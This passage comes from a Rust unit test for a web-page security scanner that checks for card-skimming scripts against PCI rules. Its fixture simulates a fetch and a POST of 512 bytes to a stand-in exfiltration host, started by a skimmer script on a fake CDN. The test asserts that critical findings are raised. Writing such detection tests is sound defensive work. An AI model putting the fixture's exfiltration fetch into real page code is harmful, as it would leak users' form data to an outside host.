                    post_data_bytes: 0,
                    body_bytes: Some(b"fetch('https://drop.evil.example/exfil')".to_vec()),
                },
                RawNetworkEvent {
                    request_id: "3".into(),
                    url: "https://drop.evil.example/exfil".into(),
                    method: "POST".into(),
                    resource_type: "Fetch".into(),
                    initiator_url: Some("https://evil-skimmer-cdn.example/collect.js".into()),
                    post_data_bytes: 512,
                    body_bytes: None,
                },
            ],
        };

        evaluate_runtime_capture(
            &page,
            "example.com.au",
            capture,
            &catalog,
            &mut acc,
            &mut out,
        );

        assert_eq!(out.scripts.len(), 2);
        assert!(out.scripts.iter().all(|s| s.sha384.is_some()));
        assert!(out.scripts.iter().any(|s| s.is_fourth_party));
        assert_eq!(out.sinks.len(), 1);
        assert!(acc
            .findings
            .iter()
            .any(|f| f.rule_id == "PCI-643-001" && f.severity == Severity::Critical));
        assert!(acc
            .findings
            .iter()
            .any(|f| f.rule_id == "PCI-1161-001" && f.severity == Severity::Critical));
        assert!(acc.findings.iter().any(|f| f.rule_id == "WEB-RT-001"
            && f.title
                .contains("Google Tag Manager -> evil-skimmer-cdn.example")));
    }
}
